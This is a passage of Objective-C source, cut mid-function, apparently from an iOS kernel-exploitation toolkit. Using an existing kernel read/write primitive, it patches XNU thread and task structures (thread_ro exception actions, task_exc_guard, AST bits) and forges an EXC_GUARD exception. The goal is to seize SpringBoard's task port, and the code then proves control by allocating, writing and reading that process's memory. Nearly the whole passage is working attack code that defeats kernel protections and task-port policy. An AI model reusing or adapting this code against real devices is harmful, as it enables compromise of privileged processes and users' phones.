            pthread_join(wakePthread, NULL);
            wakeThreadReleased = YES;
        }
        if (wakeThreadReleased) {
            if (MACH_PORT_VALID(wakeMach))
                mach_port_deallocate(mach_task_self(), wakeMach);
            free(wakeContext);
        } else if (wakePthread) {
            gRCDuoHelperQuarantined = YES;
            RCLog(logger,
                @"RC DUO CLEANUP wake_owner_quarantined=1 phase=%d reboot_required=1",
                wakePhase);
        } else {
            free(wakeContext);
        }
    }
    return success;
}

// Normal successful session end: run the same kernel exception-port API with
// a null port, then prove XNU retired the live action. The captured targetTro
// may have been replaced by thread_set_exception_ports, so every object used
// here is re-read from the live thread and validated first.
static BOOL RCClearTargetExceptionAction(
    uint64_t selfTask, uint64_t targetProc, uint64_t targetTask,
    uint64_t targetThread, uint32_t targetCtid,
    mach_port_t dummyThreadMach, uint64_t dummyThread,
    exception_mask_t masks, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (!MACH_PORT_VALID(dummyThreadMach) || !dummyThread) {
        if (error) *error = RCError(170,
            @"handler clear requires the live dummy thread port");
        return NO;
    }
    uint64_t liveTargetTro = 0, liveDummyTro = 0;
    uint64_t liveOwner = 0, liveProc = 0, liveTask = 0;
    uint64_t liveActions = 0;
    if (!RCReadPointer(targetThread + o->thread_t_tro, &liveTargetTro,
                       error, @"live target thread_ro for handler clear") ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &liveDummyTro,
                       error, @"live dummy thread_ro for handler clear") ||
        !RCReadPointer(liveTargetTro + o->thread_ro_owner, &liveOwner,
                       error, @"live thread_ro owner") ||
        !RCReadPointer(liveTargetTro + o->thread_ro_proc, &liveProc,
                       error, @"live thread_ro proc") ||
        !RCReadPointer(liveTargetTro + o->thread_ro_task, &liveTask,
                       error, @"live thread_ro task") ||
        !RCRead64(liveTargetTro + o->thread_ro_exc_actions, &liveActions,
                  error, @"live thread_ro exception actions") ||
        liveOwner != targetThread || liveProc != targetProc ||
        liveTask != targetTask) {
        if (error && !*error) *error = RCError(170,
            @"live target thread_ro did not match before handler clear");
        return NO;
    }
    if (liveActions != 0) {
        BOOL clearMayHaveChanged = NO;
        BOOL clearDummyMutexSafe = YES;
        RCLog(logger,
            @"RC DUO HANDLER clear begin tro=0x%016llx actions=0x%016llx",
            liveTargetTro, liveActions);
        if (!RCSetExceptionPortWithTRODance(
                selfTask, targetTask, targetThread, liveTargetTro,
                targetCtid, dummyThreadMach, dummyThread, liveDummyTro,
                masks, MACH_PORT_NULL,
                EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                ARM_THREAD_STATE64, NULL,
                &clearMayHaveChanged, &clearDummyMutexSafe, NULL,
                logger, error)) {
            if (!clearDummyMutexSafe && error && !*error) {
                *error = RCError(170,
                    @"handler-clear dummy mutex was not released");
            }
            return NO;
        }
        if (!clearDummyMutexSafe) {
            if (error && !*error) *error = RCError(170,
                @"handler-clear dummy mutex was not released");
            return NO;
        }
        if (!RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs,
                                logger, error, @"post-handler-clear")) {
            return NO;
        }
        RCLog(logger,
            @"RC DUO HANDLER null_port=1 changed=%d tro=0x%016llx",
            clearMayHaveChanged, liveTargetTro);
    }
    uint64_t clearedTro = 0, clearedOwner = 0;
    uint64_t clearedProc = 0, clearedTask = 0, clearedActions = 0;
    if (!RCReadPointer(targetThread + o->thread_t_tro, &clearedTro,
                       error, @"cleared target thread_ro") ||
        !RCReadPointer(clearedTro + o->thread_ro_owner, &clearedOwner,
                       error, @"cleared thread_ro owner") ||
        !RCReadPointer(clearedTro + o->thread_ro_proc, &clearedProc,
                       error, @"cleared thread_ro proc") ||
        !RCReadPointer(clearedTro + o->thread_ro_task, &clearedTask,
                       error, @"cleared thread_ro task") ||
        !RCRead64(clearedTro + o->thread_ro_exc_actions, &clearedActions,
                  error, @"cleared thread_ro exception actions") ||
        clearedOwner != targetThread || clearedProc != targetProc ||
        clearedTask != targetTask) {
        if (error && !*error) *error = RCError(170,
            @"target thread_ro did not match after handler clear");
        return NO;
    }
    BOOL clearedActionPorts = NO;
    if (!RCExceptionActionPortsAreClear(
            clearedActions, masks, o->exception_action_size,
            &clearedActionPorts, error,
            @"cleared target exception actions") ||
        !clearedActionPorts) {
        if (error && !*error) *error = RCError(170,
            @"target exception-action ports did not clear through XNU");
        return NO;
    }
    RCLog(logger,
        @"RC DUO HANDLER cleared=1 tro=0x%016llx actions=0x%016llx selected_ports=0",
        clearedTro, clearedActions);
    return YES;
}

BOOL krw_duo_owned_helper_probe(RCDuoWorkerIO *io,
                                const _Atomic BOOL *expired,
                                krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(74,
            @"owned helper proof requires exact Duo KRW");
        return NO;
    }
    gRCDuoWorkerIOQuarantined = NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetThread = 0, targetTro = 0;
    uint32_t targetCtid = 0;
    mach_port_t selfMach = MACH_PORT_NULL;
    mach_port_t dummyMach = MACH_PORT_NULL;
    mach_port_t targetMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    BOOL attached = NO, quiesced = NO, dummyMutexSafe = YES;
    BOOL actionsMayBeInstalled = NO, handoffPassed = NO;
    BOOL helperReleased = NO;
    BOOL verified = NO;
    BOOL helperCallPreflight = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-helper-call-preflight"];
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-proc state=begin");
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-proc state=done");
    selfTask = selfProc + o->proc_task;
    selfMach = mach_thread_self();
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-thread state=begin");
    if (!MACH_PORT_VALID(selfMach) ||
        !RCResolvePortKobject(selfTask, selfMach, &selfThread,
                              &operationError)) goto cleanup;
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-thread state=done");
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-dummy state=begin");
    kern_return_t kr = thread_create(mach_task_self(), &dummyMach);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-dummy state=done kr=0x%x", kr);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-dummy state=begin");
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(dummyMach) ||
        !RCResolvePortKobject(selfTask, dummyMach, &dummyThread,
                              &operationError) ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &dummyTro,
                       &operationError, @"owned dummy thread_ro")) {
        if (!operationError) operationError = RCError(75,
            @"could not create owned dummy thread");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-dummy state=done");
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-target state=begin");
    kr = thread_create(mach_task_self(), &targetMach);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-target state=done kr=0x%x", kr);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-target state=begin");
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(targetMach) ||
        !RCResolvePortKobject(selfTask, targetMach, &targetThread,
                              &operationError) ||
        !RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"owned target thread_ro") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"owned target ctid")) {
        if (!operationError) operationError = RCError(76,
            @"could not create owned target thread");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-target state=done");
    if (dummyTro == targetTro || !RCIsKernelPointer(dummyTro) ||
        !RCIsKernelPointer(targetTro)) {
        operationError = RCError(77, @"owned thread_ro pointers invalid");
        goto cleanup;
    }
    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    RCLog(logger,
        @"RC DUO OWNED_HELPER prepared=1 self=0x%016llx dummy=0x%016llx target=0x%016llx dummy_tro=0x%016llx target_tro=0x%016llx",
        selfThread, dummyThread, targetThread, dummyTro, targetTro);
    if (!RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"owned-helper-pre-tro")) goto cleanup;
    if (!helperCallPreflight) {
        RCLog(logger, @"RC DUO OWNED_HELPER setup=connect-worker state=begin");
        if (!RCDuoWorkerIOConnect(io, expired, &operationError)) goto cleanup;
        RCLog(logger, @"RC DUO OWNED_HELPER setup=connect-worker state=done");
        if (!krw_duo_attach_worker_io(io, &operationError)) goto cleanup;
        attached = YES;
    }
    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    handoffPassed = RCSetExceptionPortWithTRODance(
        selfTask, selfTask, targetThread, targetTro,
        targetCtid, dummyMach, dummyThread, dummyTro, masks, exceptionPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64, NULL,
        &actionsMayBeInstalled, &dummyMutexSafe, &helperReleased,
        logger, &operationError);
    if (handoffPassed && dummyMutexSafe) {
        exception_mask_t returnedMasks[EXC_TYPES_COUNT] = {0};
        exception_handler_t handlers[EXC_TYPES_COUNT] = {0};
        exception_behavior_t behaviors[EXC_TYPES_COUNT] = {0};
        thread_state_flavor_t flavors[EXC_TYPES_COUNT] = {0};
        mach_msg_type_number_t count = EXC_TYPES_COUNT;
        kr = thread_get_exception_ports(
            helperCallPreflight ? dummyMach : targetMach,
            EXC_MASK_BAD_ACCESS,
            returnedMasks, &count, handlers, behaviors, flavors);
        if (kr == KERN_SUCCESS) {
            for (mach_msg_type_number_t i = 0; i < count; ++i) {
                if ((returnedMasks[i] & EXC_MASK_BAD_ACCESS) &&
                    handlers[i] == exceptionPort &&
                    behaviors[i] == (EXCEPTION_STATE | MACH_EXCEPTION_CODES) &&
                    flavors[i] == ARM_THREAD_STATE64) {
                    verified = YES;
                }
                if (MACH_PORT_VALID(handlers[i]))
                    mach_port_deallocate(mach_task_self(), handlers[i]);
            }
        }
        RCLog(logger,
            @"RC DUO OWNED_HELPER mach_verify_kr=0x%x count=%u verified=%d",
            kr, count, verified);
        if (!verified && !operationError)
            operationError = RCError(78,
                @"owned exception port was not verified through Mach");
    }
    quiesced = RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                                  @"owned-helper-post-tro");

cleanup:
    // A readback of the ownerless mutex is not proof that the helper exited.
    // Keep both owned threads alive whenever the handoff did not complete.
    if (!dummyMutexSafe ||
        (attached && (!quiesced || (!handoffPassed && !helperReleased)))) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO OWNED_HELPER quarantined=1 handoff=%d mutex_safe=%d helper_released=%d quiesced=%d reboot_required=1",
            handoffPassed, dummyMutexSafe, helperReleased, quiesced);
        if (error) *error = operationError ?: RCError(79,
            @"owned helper could not be safely released");
        return NO;
    }
    BOOL dummyRestored = RCDuoUnhideDummy(dummyThread, logger);
    if (attached) krw_duo_detach_worker_io();
    if (MACH_PORT_VALID(targetMach)) {
        thread_terminate(targetMach);
        mach_port_deallocate(mach_task_self(), targetMach);
    }
    if (MACH_PORT_VALID(dummyMach) && dummyRestored) {
        thread_terminate(dummyMach);
        mach_port_deallocate(mach_task_self(), dummyMach);
    }
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    if (MACH_PORT_VALID(exceptionPort)) RCDestroyPort(exceptionPort);
    BOOL success = handoffPassed && verified && quiesced;
    RCLog(logger,
        @"RC DUO OWNED_HELPER pass=%d handoff=%d verified=%d quiesced=%d",
        success, handoffPassed, verified, quiesced);
    if (!success && error)
        *error = operationError ?: RCError(80,
            @"owned helper handoff did not complete");
    return success;
}

static BOOL RCValidateSpringBoardTaskPort(mach_port_t taskPort,
                                          pid_t expectedPID,
                                          BOOL requireRemoteMemory,
                                          krw_log_block_t logger,
                                          NSError **error) {
    task_basic_info_64_data_t basic = {0};
    mach_msg_type_number_t basicCount = TASK_BASIC_INFO_64_COUNT;
    kern_return_t basicKR = task_info(
        taskPort, TASK_BASIC_INFO_64, (task_info_t)&basic, &basicCount);
    task_dyld_info_data_t dyld = {0};
    mach_msg_type_number_t dyldCount = TASK_DYLD_INFO_COUNT;
    kern_return_t dyldKR = task_info(
        taskPort, TASK_DYLD_INFO, (task_info_t)&dyld, &dyldCount);
    pid_t observedPID = -1;
    kern_return_t pidKR = pid_for_task(taskPort, &observedPID);
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t threadCount = 0;
    kern_return_t threadsKR = task_threads(taskPort, &threads, &threadCount);
    RCLog(logger,
        @"RC DUO TASK_PORT mach_basic=0x%x dyld=0x%x pid_kr=0x%x pid=%d threads=0x%x count=%u all_image_info=0x%016llx",
        basicKR, dyldKR, pidKR, observedPID, threadsKR, threadCount,
        dyld.all_image_info_addr);
    if (threadsKR == KERN_SUCCESS) {
        for (mach_msg_type_number_t i = 0; i < threadCount; ++i) {
            if (MACH_PORT_VALID(threads[i]))
                mach_port_deallocate(mach_task_self(), threads[i]);
        }
        vm_deallocate(mach_task_self(), (vm_address_t)threads,
                      threadCount * sizeof(thread_act_t));
    }
    if (basicKR != KERN_SUCCESS ||
        basicCount != TASK_BASIC_INFO_64_COUNT ||
        pidKR != KERN_SUCCESS || observedPID != expectedPID ||
        threadsKR != KERN_SUCCESS || threadCount == 0) {
        if (error) *error = RCError(110,
            @"acquired right did not pass basic task/pid/thread validation");
        return NO;
    }
    if (!requireRemoteMemory) {
        RCLog(logger,
            @"RC DUO TASK_PORT platform_helper_validation=PASS identity=task-pid-threads remote_vm=deferred");
        return YES;
    }

    mach_vm_address_t scratch = 0;
    kern_return_t allocateKR = mach_vm_allocate(
        taskPort, &scratch, 0x4000, VM_FLAGS_ANYWHERE);
    const uint64_t canary[2] = {
        UINT64_C(0x44554f5441534b31),
        UINT64_C(0x4752415649545931),
    };
    uint64_t observed[2] = {0};
    kern_return_t writeKR = KERN_FAILURE;
    kern_return_t verifyKR = KERN_FAILURE;
    vm_size_t verifySize = 0;
    if (allocateKR == KERN_SUCCESS) {
        writeKR = mach_vm_write(
            taskPort, scratch, (vm_offset_t)(uintptr_t)canary,
            (mach_msg_type_number_t)sizeof(canary));
        if (writeKR == KERN_SUCCESS) {
            mach_vm_size_t modernVerifySize = 0;
            verifyKR = mach_vm_read_overwrite(
                taskPort, scratch, sizeof(observed),
                (mach_vm_address_t)(uintptr_t)observed,
                &modernVerifySize);
            verifySize = (vm_size_t)modernVerifySize;
        }
        mach_vm_deallocate(taskPort, scratch, 0x4000);
    }
    BOOL memoryVerified = allocateKR == KERN_SUCCESS &&
        writeKR == KERN_SUCCESS && verifyKR == KERN_SUCCESS &&
        verifySize == sizeof(observed) &&
        memcmp(canary, observed, sizeof(canary)) == 0;
    RCLog(logger,
        @"RC DUO TASK_PORT mach_vm_allocate=0x%x mach_vm_write=0x%x mach_vm_read=0x%x read_size=%llu canary=%d dyld_policy=0x%x",
        allocateKR, writeKR, verifyKR, verifySize, memoryVerified, dyldKR);
    if (!memoryVerified) {
        if (error) *error = RCError(111,
            @"task port did not pass remote read/allocate/write verification");
        return NO;
    }
    return YES;
}

static BOOL RCLogTaskMapAccessSnapshot(uint64_t selfTask,
                                       uint64_t targetTask,
                                       krw_log_block_t logger,
                                       NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t selfMap = 0, targetMap = 0;
    uint32_t selfFlags = 0, targetFlags = 0;
    NSError *operationError = nil;
    if (!RCReadSessionBegin(&operationError,
                            @"task map-access snapshot")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readOK =
        RCReadPointer(selfTask + o->task_map, &selfMap, &operationError,
                      @"self task map") &&
        RCRead32(selfTask + o->task_map_access_flags, &selfFlags,
                 &operationError, @"self task map-access flags") &&
        RCReadPointer(targetTask + o->task_map, &targetMap, &operationError,
                      @"target task map") &&
        RCRead32(targetTask + o->task_map_access_flags, &targetFlags,
                 &operationError, @"target task map-access flags");
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"task map-access snapshot");
    if (!ended && !operationError) operationError = endError;
    if (!readOK || !ended) {
        if (error) *error = operationError ?: RCError(129,
            @"task map-access snapshot failed");
        return NO;
    }
    RCLog(logger,
        @"RC DUO TASK_PORT map_snapshot self_map=0x%016llx self_flags=0x%08x self_access=%d target_map=0x%016llx target_flags=0x%08x target_access=%d",
        selfMap, selfFlags, !!(selfFlags & 0x10), targetMap, targetFlags,
        !!(targetFlags & 0x10));
    return YES;
}

static kern_return_t RCClearThreadHandlerThroughTask(
    mach_port_t taskPort, uint32_t targetCtid, exception_mask_t masks,
    krw_log_block_t logger) {
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t threadCount = 0;
    kern_return_t result = task_threads(taskPort, &threads, &threadCount);
    if (result != KERN_SUCCESS) {
        RCLog(logger,
            @"RC DUO TASK_PORT handler_task_threads=0x%x count=0",
            result);
        return result;
    }
    kern_return_t firstFailure = KERN_INVALID_ARGUMENT;
    mach_msg_type_number_t cleared = 0;
    for (mach_msg_type_number_t i = 0; i < threadCount; ++i) {
        kern_return_t clearKR = thread_set_exception_ports(
            threads[i], masks, MACH_PORT_NULL,
            EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES, THREAD_STATE_NONE);
        if (clearKR == KERN_SUCCESS) {
            ++cleared;
        } else if (firstFailure == KERN_INVALID_ARGUMENT) {
            firstFailure = clearKR;
        }
    }
    result = cleared != 0 ? KERN_SUCCESS : firstFailure;
    for (mach_msg_type_number_t i = 0; i < threadCount; ++i) {
        if (MACH_PORT_VALID(threads[i]))
            mach_port_deallocate(mach_task_self(), threads[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)threads,
                  threadCount * sizeof(thread_act_t));
    RCLog(logger,
        @"RC DUO TASK_PORT handler_task_clear=0x%x count=%u cleared=%u target_ctid=0x%x",
        result, threadCount, cleared, targetCtid);
    return result;
}

static BOOL RCAcquireTargetTaskPort(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t targetPID,
    const char *expectedProcessName, mach_port_t registeredPort,
    mach_port_t *taskPort, BOOL requireRemoteMemory,
    krw_log_block_t logger, NSError **error) {
    if (taskPort) *taskPort = MACH_PORT_NULL;
    if (!io || targetPID <= 1 || !expectedProcessName ||
        strlen(expectedProcessName) == 0 ||
        !RCHasRetainedExceptionPortCapacity() ||
        !krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(112,
            @"target task-port acquisition requires exact Duo KRW and a free retained handler slot");
        return NO;
    }
    gRCDuoWorkerIOQuarantined = NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    NSError *readbackEndError = nil;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0;
    uint64_t targetTro = 0, targetListHead = 0, targetPrev = 0;
    uint64_t troOwner = 0, troTask = 0, originalActionsPointer = 0;
    uint32_t targetCtid = 0;
    uint64_t guardWordAddress = 0, originalGuardWord = 0;
    uint64_t deliverGuardWord = 0, machInfoAddress = 0;
    uint64_t codeAddress = 0, astWordAddress = 0;
    uint64_t originalMachInfo = 0, originalCode = 0;
    uint64_t restoreMachInfo = 0, restoreCode = 0;
    uint64_t originalASTWord = 0, guardCode = 0, astWord = 0;
    uint64_t taskPortWordAddress = 0, originalTaskPortWord = 0;
    uint64_t policyWordAddress = 0, originalPolicyWord = 0;
    mach_port_t dummyMach = MACH_PORT_NULL;
    uint64_t dummyThread = 0, dummyTro = 0;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    mach_port_t acquiredTask = MACH_PORT_NULL;
    RCDuoDefaultExceptionMessage message = {0};
    BOOL attached = NO, guardPatched = NO, guardFieldsPatched = NO;
    BOOL dummyMutexSafe = YES, helperReleased = NO;
    BOOL actionsMayBeInstalled = NO, messageReceived = NO;
    BOOL messageReplied = NO, handlerCleared = NO;
    BOOL postWakeRestored = NO, taskPortUpgraded = NO;
    BOOL taskPolicyBypassed = NO;
    BOOL registeredPortGrafted = NO;
    BOOL verified = NO, success = NO;
    // This path injects only EXC_GUARD. Keeping the temporary action scoped
    // to that one class also makes the public parked-thread clear exact.
    exception_mask_t masks = EXC_MASK_GUARD;

    // Attach the foreground worker first. Every expensive discovery read now
    // runs in the foreground process instead of stretching the background
    // controller's ANE carrier across tens of seconds per object.
    if (!RCDuoWorkerIOConnect(io, expired, &operationError) ||
        !krw_duo_attach_worker_io(io, &operationError)) goto cleanup;
    attached = YES;
    if (!RCDuoWorkerIOReadSessionBegin(io, &operationError)) goto cleanup;
    RCLog(logger,
        @"RC DUO TASK_PORT begin pid=%d expected=%s slide=0x%016llx worker_first=1 read_session=1 registered_port=0x%x",
        targetPID, expectedProcessName, info.kernelSlide, registeredPort);
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"target proc name") ||
        strcmp(targetName, expectedProcessName) != 0) {
        if (!operationError) operationError = RCError(113,
            [NSString stringWithFormat:
                @"target PID name '%s' did not match expected '%s'",
                targetName, expectedProcessName]);
        goto cleanup;
    }
    targetListHead = targetTask + o->task_threads;
    if (!RCReadPointer(targetListHead, &targetThread, &operationError,
                       @"SpringBoard first thread") ||
        !RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"SpringBoard thread_ro") ||
        !RCReadPointer(targetThread + o->thread_task_threads + 8,
                       &targetPrev, &operationError,
                       @"SpringBoard first-thread predecessor") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"SpringBoard first-thread ctid") ||
        !RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"SpringBoard thread_ro owner") ||
        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"SpringBoard thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"SpringBoard exception actions")) goto cleanup;
    if (troOwner != targetThread || troTask != targetTask ||
        targetPrev != targetListHead || targetCtid == 0 ||
        originalActionsPointer != 0) {
        operationError = RCError(114,
            @"SpringBoard head thread was not a clean exception target");
        goto cleanup;
    }

    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    uint64_t machInfo = RCOSReasonGuard;
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    uint64_t astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if ((guard & 0xffff0000U) || (originalASTWord & astBit)) {
        operationError = RCError(115,
            @"SpringBoard guard snapshot was not safe to arm");
        goto cleanup;
    }
    BOOL exactGuardWrites = krw_uses_socket_carrier();
    BOOL guardMonotonic = NO;
    BOOL guardSnapshotReady = RCGuardPrepareSnapshot(
        exactGuardWrites, originalMachInfo, originalCode, machInfo, guardCode,
        &restoreMachInfo, &restoreCode, &guardMonotonic);
    RCLog(logger,
        @"RC DUO TASK_PORT GUARD_SNAPSHOT ready=%d exact_writes=%d socket=%d monotonic=%d task=0x%016llx thread=0x%016llx info_addr=0x%016llx code_addr=0x%016llx original_info=0x%016llx original_code=0x%016llx restore_info=0x%016llx restore_code=0x%016llx target_info=0x%016llx target_code=0x%016llx",
        guardSnapshotReady, exactGuardWrites, krw_uses_socket_carrier(),
        guardMonotonic, targetTask, targetThread, machInfoAddress,
        codeAddress, originalMachInfo, originalCode, restoreMachInfo,
        restoreCode, machInfo, guardCode);
    if (!guardSnapshotReady) {
        operationError = RCError(115,
            @"SpringBoard guard snapshot was not safe to arm");
        goto cleanup;
    }

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    kern_return_t kr = thread_create(mach_task_self(), &dummyMach);
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(dummyMach) ||
        !RCResolvePortKobject(selfTask, dummyMach, &dummyThread,
                              &operationError) ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &dummyTro,
                       &operationError, @"task-port dummy thread_ro")) {
        if (!operationError) operationError = RCError(116,
            @"could not create task-port dummy thread");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TASK_PORT target proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x dummy=0x%016llx",
        targetProc, targetTask, targetThread, targetTro, targetCtid,
        dummyThread);

    // All discovery and snapshots above share one relay freeze/restore. Close
    // it before the first exact write; write APIs intentionally reject an
    // open read transaction so a failure cannot silently corrupt the relay.
    if (!RCDuoWorkerIOReadSessionEnd(io, &operationError)) goto cleanup;

    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task-port task_exc_guard delivery")) goto cleanup;
    guardFieldsPatched = YES;
    if (!RCWriteMonotonicMax64(machInfoAddress, machInfo,
                               &operationError,
                               @"task-port mach_exc guard type") ||
        !RCWriteMonotonicMax64(codeAddress, guardCode,
                               &operationError,
                               @"task-port mach_exc guard code")) {
        goto cleanup;
    }
    uint64_t armedGuard = 0, armedInfo = 0, armedCode = 0;
    if (!RCReadSessionBegin(&operationError,
                            @"task-port guard readback")) goto cleanup;
    BOOL armedReadback =
        RCRead64(guardWordAddress, &armedGuard, &operationError,
                 @"task-port guard readback") &&
        RCRead64(machInfoAddress, &armedInfo, &operationError,
                 @"task-port info readback") &&
        RCRead64(codeAddress, &armedCode, &operationError,
                 @"task-port code readback");
    BOOL armedSessionEnded = RCReadSessionEnd(
        &readbackEndError, @"task-port guard readback");
    if (!armedSessionEnded && !operationError)
        operationError = readbackEndError;
    if (!armedReadback || !armedSessionEnded ||
        armedGuard != deliverGuardWord || armedInfo != machInfo ||
        armedCode != guardCode ||
        !RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"task-port-pre-tro")) {
        if (!operationError) operationError = RCError(117,
            @"SpringBoard guard fields did not verify");
        goto cleanup;
    }

    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = {
            // Keep TASK_EXC_GUARD_MP_FATAL cleared until the exception reply
            // has resumed the target. Restoring it while the thread is still
            // parked makes the in-flight guard fatal and invalidates the
            // acquired thread right before handler cleanup.
            machInfoAddress, codeAddress,
        },
        .restoreValue = {
            restoreMachInfo, restoreCode,
        },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread, targetTro, targetCtid,
            dummyMach, dummyThread, dummyTro, masks, exceptionPort,
            EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, &helperReleased,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    RCLog(logger,
        @"RC DUO TASK_PORT exception_action=installed behavior=DEFAULT ast=issued");

    uint32_t exceptionTimeoutMS = MACH_PORT_VALID(registeredPort) ?
        kRCDuoHelperTransportTimeoutMs : 10000;
    if (!RCWaitDefaultException(exceptionPort, &message,
                                exceptionTimeoutMS,
                                &operationError,
                                @"target task-port EXC_GUARD")) {
        goto cleanup;
    }
    messageReceived = YES;
    BOOL validGuard = message.exception == EXC_GUARD &&
        message.codeCount >= 1 &&
        (message.code[0] == guardCode ||
         ((message.code[0] >> 61) == GUARD_TYPE_MACH_PORT &&
          (message.code[0] & UINT64_C(0xffffffff)) == UINT64_C(0xf503)));
    RCLog(logger,
        @"RC DUO TASK_PORT exception_received=1 valid_guard=%d exception=%u code=0x%016llx thread_port=0x%x task_port=0x%x",
        validGuard, message.exception,
        message.codeCount ? message.code[0] : 0,
        message.thread.name, message.task.name);
